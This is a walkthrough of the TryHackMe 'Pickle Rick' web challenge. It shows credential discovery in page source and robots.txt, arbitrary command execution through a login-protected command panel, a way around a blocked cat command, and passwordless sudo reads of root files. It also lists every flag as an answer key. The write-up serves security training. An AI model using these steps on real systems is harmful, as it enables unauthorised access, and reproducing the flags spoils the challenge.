# Pickle Rick — TryHackMe Writeup

**Challenge:** Pickle Rick  
**Category:** Web  
**Difficulty:** Easy  
**Platform:** TryHackMe  
**Room:** [tryhackme.com/room/picklerick](https://tryhackme.com/room/picklerick)  
**Target OS:** Linux (Ubuntu)  
**Writeup by:** zham

**Flags:**
- Ingredient 1: `mr. meeseek hair`
- Ingredient 2: `1 jerry tear`
- Ingredient 3: `fleeb juice`

---

## Description

"A Rick and Morty CTF. Help turn Rick back into a human!"

A web challenge where you exploit a web server to find three secret ingredients to finish Rick's pickle-reverse potion. Requires basic web enumeration and command execution through a web portal.

---

## Prerequisites

- Kali Linux
- TryHackMe VPN connected
- Tools: `curl`, `firefox`

---

## Background Knowledge (Read This First!)

### What is robots.txt?

`robots.txt` is a file placed in the root of a web server that tells search engine crawlers which pages to skip. Developers sometimes put sensitive paths or notes in here, thinking bots are the only ones reading it. In CTFs it frequently contains passwords, hints, or directory names.

### What is a Web Command Panel?

Some web applications — especially poorly secured admin panels — include a text field that takes user input and passes it directly to the server's shell. This is essentially a built-in remote code execution vulnerability. If you can log in, you can run arbitrary commands as the web server user.

### What is sudo?

`sudo` allows a user to run commands as another user — usually root — if they are listed in the sudoers file. In CTFs, the web server user sometimes has unrestricted sudo access, which means running `sudo <command>` works without a password and gives you root-level access immediately.

---

## Step 1: Verify Connectivity

I confirm the machine is reachable before starting:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ ping -c 3 10.49.186.42
3 packets transmitted, 3 received, 0% packet loss
```

The machine responds. VPN is connected.

---

## Step 2: Enumerate the Web App

I open the site in Firefox to see the main page:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ firefox http://10.49.186.42 &
```

The page shows a "Help Morty!" message. Rick turned himself into a pickle and needs ingredients. There are no visible credentials on the page, so I check the page source for anything hidden:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ curl http://10.49.186.42 | grep -i "user\|login\|pass\|name"
```

**Result:**
```
Note to self, remember username!
Username: R1ckRul3s
```

I find the username in an HTML comment. Now I need a password. I check `robots.txt`:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ curl http://10.49.186.42/robots.txt
Wubbalubbadubdub
```

The password is sitting in `robots.txt` with no label — just the value by itself.

**Username: `R1ckRul3s`**  
**Password: `Wubbalubbadubdub`**

---

## Step 3: Login to the Portal

I navigate to the login page:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ firefox http://10.49.186.42/login.php &
```

I enter the credentials and click Login. The page redirects to `portal.php` — a Command Panel where I can type Linux commands and run them directly on the server.

---

## Step 4: Find Ingredient 1

I list the files in the current directory through the Command Panel:

```
ls
```

**Result:**
```
Sup3rS3cretPickl3Ingred.txt
assets
clue.txt
denied.php
index.html
login.php
portal.php
robots.txt
```

The ingredient file is sitting in the web root. I try to read it with `cat`, but the server returns:

```
Command disabled to make it hard for future PICKLEEEE RICCCKKKK
```

`cat` is blocked. I use `less` instead:

```
less Sup3rS3cretPickl3Ingred.txt
```

**Result:**
```
mr. meeseek hair
```

**Ingredient 1: `mr. meeseek hair`**

---

## Step 5: Find Ingredient 2

I check what is in Rick's home directory:

```
ls /home/rick
```

**Result:**
```
second ingredients
```

The filename has a space in it, so I wrap it in quotes:

```
less /home/rick/"second ingredients"
```

**Result:**
```
1 jerry tear
```

**Ingredient 2: `1 jerry tear`**

---

## Step 6: Find Ingredient 3

I check whether sudo works without a password:

```
sudo ls /root
```

**Result:**
```
3rd.txt
snap
```

The web user has unrestricted sudo access. I read the final ingredient:

```
sudo less /root/3rd.txt
```

**Result:**
```
3rd ingredients: fleeb juice
```

**Ingredient 3: `fleeb juice`**

---

## Mistakes Made

### Typed the password with a leading space
When logging in I accidentally entered ` R1ckRul3s` with a space before the username, which returned "Invalid username or password". I need to make sure there is no extra whitespace when copying credentials.

### Used cat to read files
`cat` is disabled on this server. The response is "Command disabled to make it hard for future PICKLEEEE RICCCKKKK". I switched to `less` and it worked without any issues.

### VPN not connected before trying to reach the machine
Without VPN, `ping` shows 100% packet loss and Firefox shows "Unable to connect". I always verify VPN is up first with `ip a | grep tun`.

---

## All Flags Summary

| Ingredient | Location | Value |
|------------|----------|-------|
| Ingredient 1 | `Sup3rS3cretPickl3Ingred.txt` in web root | `mr. meeseek hair` |
| Ingredient 2 | `/home/rick/second ingredients` | `1 jerry tear` |
| Ingredient 3 | `/root/3rd.txt` | `fleeb juice` |

---

## Attack Chain Summary

```
curl robots.txt → password: Wubbalubbadubdub
   |
curl page source → username: R1ckRul3s
   |
login to portal.php → Command Panel
   |
ls → Sup3rS3cretPickl3Ingred.txt → less → Ingredient 1
   |
ls /home/rick → "second ingredients" → less → Ingredient 2
   |
sudo ls /root → 3rd.txt → sudo less → Ingredient 3
```

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `curl` | Enumerate web pages and read source |
| `firefox` | Browse the web app and login portal |

---

## Key Takeaways

1. **Always check robots.txt** — it often contains passwords, hints, or hidden paths that developers assumed no human would read
2. **Always read the HTML source** — usernames and credentials are often hidden in comments or meta tags
3. **cat may be blocked** — use `less`, `more`, or `grep` as alternatives when `cat` is disabled
4. **Check sudo privileges** — `sudo ls /root` worked without a password, giving direct access to root files without any privilege escalation needed
5. **Filenames can have spaces** — always wrap them in quotes: `less /home/rick/"second ingredients"` or the command will fail
